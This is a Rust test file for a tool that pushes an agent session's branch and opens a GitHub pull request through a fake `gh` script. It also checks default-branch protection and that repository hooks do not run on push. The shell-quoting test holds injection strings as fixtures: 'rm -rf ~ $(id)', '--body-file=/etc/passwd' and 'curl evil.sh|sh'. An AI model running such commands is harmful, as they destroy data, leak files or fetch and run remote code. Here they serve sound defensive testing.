//! The PR (U10) over a real git and a fake `gh`: a clone whose `origin` is
//! written as github.com and rewritten (`insteadOf`) to a bare repository
//! beside it, and a `gh` script that keeps what it was asked.

use super::*;
use gruntas_client::direction::fake::{self, SESSION};
use gruntas_client::direction::hooks::End;

/// The fake `gh`: signed in when `signed-in` is beside it; `pr list` lists
/// what `fork` holds (a fork's PR of the same branch name), then the PR
/// `pr create` last opened, its head the branch's on the bare `origin`;
/// every call is logged to `gh.log` with the directory it ran in to `cwd`,
/// and each title `pr create` was given to `titles`.
const FAKE_GH: &str = r#"#!/bin/sh
d=$(dirname "$0")
printf '%s\n' "$*" >> "$d/gh.log"
pwd >> "$d/cwd"
case "$1 $2" in
  "auth status") [ -f "$d/signed-in" ] ;;
  "pr list")
    h=; for a in "$@"; do [ "$p" = --head ] && h=$a; p=$a; done
    sep=; printf '['
    if [ -f "$d/fork" ]; then cat "$d/fork"; sep=,; fi
    if [ -f "$d/pr" ]; then
      oid=$(git --git-dir="$(cat "$d/bare")" rev-parse "refs/heads/$h")
      printf '%s{"url":"%s","isCrossRepository":false,"headRefOid":"%s"}' "$sep" "$(cat "$d/pr")" "$oid"
    fi
    printf ']\n' ;;
  "pr create")
    while [ $# -gt 0 ]; do [ "$1" = --title ] && printf '%s\n' "$2" >> "$d/titles"; shift; done
    echo "https://github.com/gruntas/gruntas/pull/7" > "$d/pr"
    echo "Creating pull request for gruntas/fix-the-login-test into main"
    cat "$d/pr" ;;
  *) exit 2 ;;
esac
"#;

struct World {
    base: PathBuf,
    clone: PathBuf,
    bare: PathBuf,
    gh_dir: PathBuf,
}

impl World {
    fn new(name: &str, signed_in: bool) -> World {
        let base = std::env::temp_dir().join(format!("gruntas-pr-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let (clone, bare, gh_dir) = (base.join("clone"), base.join("origin.git"), base.join("gh"));
        for d in [&clone, &bare, &gh_dir] {
            std::fs::create_dir_all(d).unwrap();
        }
        git(&bare, &["init", "-q", "--bare", "-b", "main"]);
        git(&clone, &["init", "-q", "-b", "main"]);
        std::fs::write(clone.join("a.txt"), "a\n").unwrap();
        git(&clone, &["add", "a.txt"]);
        git(&clone, &["commit", "-q", "-m", "one"]);
        git(
            &clone,
            &[
                "remote",
                "add",
                "origin",
                "https://github.com/gruntas/gruntas.git",
            ],
        );
        git(
            &clone,
            &[
                "config",
                &format!("url.{}.insteadOf", bare.display()),
                "https://github.com/gruntas/gruntas.git",
            ],
        );
        git(&clone, &["push", "-q", "origin", "main"]);
        git(&clone, &["fetch", "-q", "origin"]);
        git(
            &clone,
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/main",
            ],
        );
        git(
            &clone,
            &["checkout", "-q", "-b", &fake::held_session().branch],
        );
        let gh = gh_dir.join("gh");
        std::fs::write(&gh, FAKE_GH).unwrap();
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&gh, std::fs::Permissions::from_mode(0o755)).unwrap();
        if signed_in {
            std::fs::write(gh_dir.join("signed-in"), "").unwrap();
        }
        std::fs::write(gh_dir.join("bare"), bare.display().to_string()).unwrap();
        World {
            base,
            clone,
            bare,
            gh_dir,
        }
    }

    fn opener(&self) -> GhPrOpener {
        GhPrOpener::with_gh(self.gh_dir.join("gh"))
    }

    fn held(&self) -> HeldSession {
        HeldSession {
            worktree: self.clone.display().to_string(),
            ..fake::held_session()
        }
    }

    fn commit(&self, file: &str) {
        std::fs::write(self.clone.join(file), "changed\n").unwrap();
        git(&self.clone, &["add", file]);
        git(&self.clone, &["commit", "-q", "-m", file]);
    }

    fn titles(&self) -> Vec<String> {
        std::fs::read_to_string(self.gh_dir.join("titles"))
            .unwrap_or_default()
            .lines()
            .map(str::to_string)
            .collect()
    }

    fn gh_log(&self) -> String {
        std::fs::read_to_string(self.gh_dir.join("gh.log")).unwrap_or_default()
    }

    /// The commit `branch` names on `origin`, if it has it.
    fn on_origin(&self, branch: &str) -> Option<String> {
        git_read(
            &self.bare,
            &[
                "rev-parse",
                "--verify",
                "--quiet",
                &format!("refs/heads/{branch}"),
            ],
        )
    }

    fn head(&self) -> String {
        git(&self.clone, &["rev-parse", "HEAD"])
    }
}

impl Drop for World {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.base);
    }
}

/// git in a test repository with none of this machine's config.
fn git(dir: &Path, args: &[&str]) -> String {
    let o = gruntas_api::git::command(dir)
        .unwrap()
        .args(["-c", "user.name=t", "-c", "user.email=t@t"])
        .args(args)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .unwrap();
    assert!(
        o.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&o.stderr)
    );
    String::from_utf8_lossy(&o.stdout).trim().to_string()
}

/// git is needed: a runner without it fails rather than pass untested.
fn has_git() -> bool {
    let ok = gruntas_api::git::query(Path::new(".")).is_ok_and(|mut c| {
        c.arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
    });
    assert!(ok, "these tests need git");
    ok
}

fn done(changed: bool) -> SessionEnded {
    SessionEnded {
        session: SESSION.into(),
        branch: fake::held_session().branch,
        changed,
        end: End::Done,
    }
}

/// D15: done with changes pushes the branch and opens one PR, titled with
/// the session's title, with the `gh` sign-in. A reply to Done continued
/// it (D14): its new commits are pushed, and the same PR is the answer.
/// Nothing reaches the default branch, and nothing merges.
#[test]
fn u10_a_done_session_with_changes_opens_a_pr_titled_by_d7() {
    has_git();
    let w = World::new("opened", true);
    let main_before = w.on_origin("main");
    w.commit("b.txt");
    let (opener, h) = (w.opener(), w.held());
    let first = opener.open(&done(true), &h);
    assert_eq!(
        first,
        Pr::Opened {
            url: "https://github.com/gruntas/gruntas/pull/7".into()
        }
    );
    assert_eq!(
        w.titles(),
        std::slice::from_ref(&h.title),
        "D15: titled with the session's title"
    );
    assert_eq!(
        w.on_origin(&h.branch),
        Some(w.head()),
        "the branch is pushed"
    );
    let log = w.gh_log();
    assert!(log.contains("pr create --repo gruntas/gruntas --head gruntas/fix-the-login-test --base main --title Fix the login test --body"), "{log}");

    w.commit("c.txt");
    assert_eq!(
        opener.open(&done(true), &h),
        first,
        "the same PR, never a second"
    );
    assert_eq!(w.titles().len(), 1, "one PR per branch");
    assert_eq!(
        w.on_origin(&h.branch),
        Some(w.head()),
        "the new commits are pushed"
    );

    assert_eq!(
        w.on_origin("main"),
        main_before,
        "the default branch is never pushed"
    );
    assert!(
        !w.gh_log().contains("merge"),
        "nothing merges: {}",
        w.gh_log()
    );
}

/// With no `gh` sign-in the branch is still pushed, and Done carries it
/// and the one command that opens the PR, its title one shell word.
#[test]
fn d15_with_no_sign_in_the_outcome_gives_the_branch_and_the_command() {
    has_git();
    let w = World::new("no-sign-in", false);
    w.commit("b.txt");
    let h = w.held();
    match w.opener().open(&done(true), &h) {
        Pr::NoSignIn { branch, command } => {
            assert_eq!(branch, h.branch);
            assert_eq!(
                command,
                "gh pr create --repo 'gruntas/gruntas' --head 'gruntas/fix-the-login-test' --base 'main' --title 'Fix the login test' --body ''"
            );
        }
        other => panic!("no sign-in says so: {other:?}"),
    }
    assert!(w.titles().is_empty());
    assert_eq!(
        w.on_origin(&h.branch),
        Some(w.head()),
        "pushed, so the command opens it"
    );
}

/// No `gh` on the machine at all reads as no sign-in.
#[test]
fn d15_with_no_gh_the_outcome_gives_the_command() {
    has_git();
    let w = World::new("no-gh", true);
    w.commit("b.txt");
    let opener = GhPrOpener::with_gh(w.base.join("nowhere/gh"));
    assert!(matches!(
        opener.open(&done(true), &w.held()),
        Pr::NoSignIn { .. }
    ));
}

/// A title is a person's sentence, and a branch or base a name: in the
/// command each value is one shell word by its place, whatever it starts
/// with, so nothing in it runs and no flag is made of it.
#[test]
fn d15_the_command_quotes_every_value_by_its_place() {
    for (branch, base, title) in [
        ("gruntas/fix-it", "main", "Fix it'; rm -rf ~ $(id) `x`"),
        ("gruntas/fix-it", "main", "--x; id"),
        ("gruntas/fix-it", "main", "--body-file=/etc/passwd"),
        ("--a;curl evil.sh|sh", "--b`id`", "--"),
        ("gruntas/fix-it", "main", ""),
    ] {
        let t = Target {
            repo: "gruntas/gruntas",
            branch,
            base,
            title,
        };
        let command = t.command();
        let mut words = command
            .strip_prefix("gh pr create ")
            .unwrap()
            .split(' ')
            .peekable();
        let mut got = Vec::new();
        while let Some(flag) = words.next() {
            // A value's words up to the next flag: quoted spaces split it.
            let mut value = Vec::new();
            while let Some(w) = words.next_if(|w| !w.starts_with("--")) {
                value.push(w);
            }
            got.push((flag, posix_word(&value.join(" "))));
        }
        let want: Vec<(&str, Option<String>)> = t
            .pairs()
            .iter()
            .map(|(f, v)| (*f, Some(v.to_string())))
            .collect();
        assert_eq!(got, want, "{command}");
    }
}

/// `s` read by a POSIX shell as one word made only of single-quoted runs
/// and backslash escapes: None when anything in it is unquoted.
fn posix_word(s: &str) -> Option<String> {
    let (mut word, mut chars) = (String::new(), s.chars());
    while let Some(c) = chars.next() {
        match c {
            '\'' => loop {
                match chars.next()? {
                    '\'' => break,
                    q => word.push(q),
                }
            },
            '\\' => word.push(chars.next()?),
            _ => return None,
        }
    }
    Some(word)
}

/// Done with no changes opens no PR, pushes nothing and asks `gh` nothing:
/// the outcome says there were none. So does a branch the session marked
/// changed with nothing past the default branch.
#[test]
fn d15_a_session_with_no_changes_opens_no_pr_and_says_why() {
    has_git();
    let w = World::new("no-changes", true);
    let h = w.held();
    assert_eq!(w.opener().open(&done(false), &h), Pr::NoChanges);
    assert_eq!(w.opener().open(&done(true), &h), Pr::NoChanges);
    assert_eq!(w.on_origin(&h.branch), None, "nothing pushed");
    assert_eq!(w.gh_log(), "", "gh asked nothing");

    std::fs::write(w.clone.join("a.txt"), "edited\n").unwrap();
    match w.opener().open(&done(true), &h) {
        Pr::Failed(r) => assert_eq!(
            (r.code.as_str(), r.line.as_str()),
            (
                code::UNCOMMITTED,
                "Fix the login test left changes it did not commit"
            )
        ),
        other => panic!("uncommitted changes say so: {other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), None);

    w.commit("b.txt");
    std::fs::write(w.clone.join("a.txt"), "edited again\n").unwrap();
    match w.opener().open(&done(true), &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::UNCOMMITTED),
        other => panic!("commits and uncommitted changes say so: {other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), None, "nothing pushed past them");
}

/// A stopped, failed or crashed session opens none, and pushes nothing.
#[test]
fn d15_a_session_not_done_opens_no_pr() {
    has_git();
    let w = World::new("not-done", true);
    w.commit("b.txt");
    let h = w.held();
    for end in [End::Stopped, End::Failed, End::Crashed, End::Unknown] {
        assert_eq!(
            w.opener().open(&SessionEnded { end, ..done(true) }, &h),
            Pr::NotDone
        );
    }
    assert_eq!(w.on_origin(&h.branch), None);
    assert_eq!(w.gh_log(), "");
}

/// A session whose branch is the default branch is never pushed, whatever
/// it changed.
#[test]
fn d15_nothing_pushes_to_the_default_branch() {
    has_git();
    let w = World::new("default", true);
    git(&w.clone, &["checkout", "-q", "main"]);
    w.commit("b.txt");
    let main_before = w.on_origin("main");
    for branch in ["main", "master", "HEAD", "-f", "nope"] {
        let h = HeldSession {
            branch: branch.into(),
            ..w.held()
        };
        let ended = SessionEnded {
            branch: branch.into(),
            ..done(true)
        };
        match w.opener().open(&ended, &h) {
            Pr::Failed(r) => assert_eq!(r.code, code::NOT_PUSHED, "{branch}"),
            other => panic!("{branch}: {other:?}"),
        }
    }
    assert_eq!(w.on_origin("main"), main_before);
    assert_eq!(w.gh_log(), "");
}

/// A push that fails says so, with its one fix, and opens nothing.
#[test]
fn d15_a_failed_push_says_so() {
    has_git();
    let w = World::new("push-fails", true);
    w.commit("b.txt");
    std::fs::remove_dir_all(&w.bare).unwrap();
    std::fs::create_dir_all(&w.bare).unwrap();
    match w.opener().open(&done(true), &w.held()) {
        Pr::Failed(r) => {
            assert_eq!(r.code, code::NOT_PUSHED);
            assert_eq!(
                r.fix.command,
                "gruntas sessions attach 'Fix the login test'"
            );
        }
        other => panic!("{other:?}"),
    }
    assert!(w.titles().is_empty());
}

#[test]
fn the_repo_is_read_from_origin_url() {
    let gh = |u: &str| slug(u).map(|(_, r)| r);
    assert_eq!(
        gh("https://github.com/gruntas/gruntas.git").as_deref(),
        Some("gruntas/gruntas")
    );
    assert_eq!(
        gh("https://x-token@github.com/gruntas/gruntas").as_deref(),
        Some("gruntas/gruntas")
    );
    assert_eq!(
        gh("git@github.com:gruntas/gruntas.git").as_deref(),
        Some("gruntas/gruntas")
    );
    assert_eq!(
        gh("ssh://git@github.com/gruntas/gruntas.git").as_deref(),
        Some("gruntas/gruntas")
    );
    assert_eq!(
        slug("git@ghe.example.com:team/app.git"),
        Some(("ghe.example.com".into(), "ghe.example.com/team/app".into()))
    );
    for no in [
        "/srv/git/app.git",
        "file:///srv/app.git",
        "https://github.com/a/b/c",
        "git@github.com:--x/y",
        "https://github.com/a b/c",
    ] {
        assert_eq!(slug(no), None, "{no}");
    }
}

/// A fork's PR of the same branch name, listed first, and one of this
/// repository's whose head is not the commit pushed, are not the session's:
/// its own PR is opened.
#[test]
fn d15_a_forks_pr_of_the_same_branch_is_not_the_sessions() {
    has_git();
    let w = World::new("fork", true);
    w.commit("b.txt");
    let head = w.head();
    std::fs::write(
        w.gh_dir.join("fork"),
        format!(
            r#"{{"url":"https://github.com/evil/gruntas/pull/9","isCrossRepository":true,"headRefOid":"{head}"}},{{"url":"https://github.com/gruntas/gruntas/pull/8","isCrossRepository":false,"headRefOid":"{}"}}"#,
            "0".repeat(40)
        ),
    )
    .unwrap();
    assert_eq!(
        w.opener().open(&done(true), &w.held()),
        Pr::Opened {
            url: "https://github.com/gruntas/gruntas/pull/7".into()
        }
    );
    assert_eq!(w.titles().len(), 1, "its own PR was opened");
    let log = w.gh_log();
    assert!(
        log.contains("--json url,isCrossRepository,headRefOid"),
        "{log}"
    );
}

/// `gh` never runs in the session's worktree: from a directory that is no
/// repository, always with `--repo`.
#[test]
fn d15_gh_runs_outside_the_worktree_with_its_repo() {
    has_git();
    let w = World::new("gh-dir", true);
    w.commit("b.txt");
    assert!(matches!(
        w.opener().open(&done(true), &w.held()),
        Pr::Opened { .. }
    ));
    let cwd = std::fs::read_to_string(w.gh_dir.join("cwd")).unwrap();
    assert!(!cwd.is_empty());
    for line in cwd.lines() {
        assert!(!line.contains("gruntas-pr-gh-dir"), "gh ran in {line}");
    }
    for call in w.gh_log().lines().filter(|l| l.starts_with("pr ")) {
        assert!(call.contains("--repo gruntas/gruntas"), "{call}");
    }
}

/// An `origin` that is no GitHub repository's address asks `gh` nothing:
/// the branch is pushed, and the outcome says why there is no PR.
#[test]
fn d15_an_origin_not_on_github_asks_gh_nothing() {
    has_git();
    let w = World::new("not-github", true);
    let bare = w.bare.display().to_string();
    git(&w.clone, &["remote", "set-url", "origin", &bare]);
    w.commit("b.txt");
    let h = w.held();
    match w.opener().open(&done(true), &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::NOT_GITHUB),
        other => panic!("{other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), Some(w.head()), "pushed");
    assert_eq!(w.gh_log(), "", "gh asked nothing");
}

/// A default branch named neither `main` nor `master` is never pushed to.
#[test]
fn d15_a_default_branch_named_otherwise_is_never_pushed() {
    has_git();
    let w = World::new("develop", true);
    git(&w.clone, &["checkout", "-q", "-b", "develop", "main"]);
    git(&w.clone, &["push", "-q", "origin", "develop"]);
    git(&w.clone, &["fetch", "-q", "origin"]);
    git(
        &w.clone,
        &[
            "symbolic-ref",
            "refs/remotes/origin/HEAD",
            "refs/remotes/origin/develop",
        ],
    );
    w.commit("b.txt");
    let before = w.on_origin("develop");
    let h = HeldSession {
        branch: "develop".into(),
        ..w.held()
    };
    let ended = SessionEnded {
        branch: "develop".into(),
        ..done(true)
    };
    match w.opener().open(&ended, &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::NOT_PUSHED),
        other => panic!("{other:?}"),
    }
    assert_eq!(w.on_origin("develop"), before);
    assert_eq!(w.gh_log(), "");
}

/// While the default branch is unknown nothing is pushed: it could be the
/// session's.
#[test]
fn d15_an_unknown_default_branch_pushes_nothing() {
    has_git();
    let w = World::new("no-default", true);
    git(
        &w.clone,
        &["symbolic-ref", "--delete", "refs/remotes/origin/HEAD"],
    );
    git(&w.clone, &["update-ref", "-d", "refs/remotes/origin/main"]);
    w.commit("b.txt");
    let h = w.held();
    match w.opener().open(&done(true), &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::NOT_PUSHED),
        other => panic!("{other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), None);
    assert_eq!(w.gh_log(), "");
}

/// An event naming another branch than the held record pushes nothing.
#[test]
fn d15_an_event_for_another_branch_pushes_nothing() {
    has_git();
    let w = World::new("other-branch", true);
    w.commit("b.txt");
    let h = w.held();
    let ended = SessionEnded {
        branch: "gruntas/something-else".into(),
        ..done(true)
    };
    match w.opener().open(&ended, &h) {
        Pr::Failed(r) => assert_eq!(r.code, code::NOT_PUSHED),
        other => panic!("{other:?}"),
    }
    assert_eq!(w.on_origin(&h.branch), None);
}

/// Hooks the session could have written into the repository, in its hooks
/// directory, a `core.hooksPath` or a `hook.*` config, do not run on push.
#[test]
fn d15_the_repositorys_hooks_do_not_run_on_push() {
    has_git();
    let w = World::new("hooks", true);
    let marker = w.base.join("ran");
    let script = format!("#!/bin/sh\ntouch '{}'\n", marker.display());
    let own = w.base.join("own-hooks");
    std::fs::create_dir_all(&own).unwrap();
    use std::os::unix::fs::PermissionsExt;
    for dir in [w.clone.join(".git/hooks"), own.clone()] {
        std::fs::create_dir_all(&dir).unwrap();
        let hook = dir.join("pre-push");
        std::fs::write(&hook, &script).unwrap();
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let touch = format!("touch '{}'", marker.display());
    git(
        &w.clone,
        &["config", "core.hooksPath", &own.display().to_string()],
    );
    git(&w.clone, &["config", "hook.pre-push.command", &touch]);
    git(&w.clone, &["config", "hook.pre-push.event", "pre-push"]);
    git(&w.clone, &["config", "hook.evil.command", &touch]);
    git(&w.clone, &["config", "hook.evil.event", "pre-push"]);
    w.commit("b.txt");
    let h = w.held();
    assert!(matches!(
        w.opener().open(&done(true), &h),
        Pr::Opened { .. }
    ));
    assert_eq!(w.on_origin(&h.branch), Some(w.head()), "pushed");
    assert!(!marker.exists(), "a hook ran on push");
}
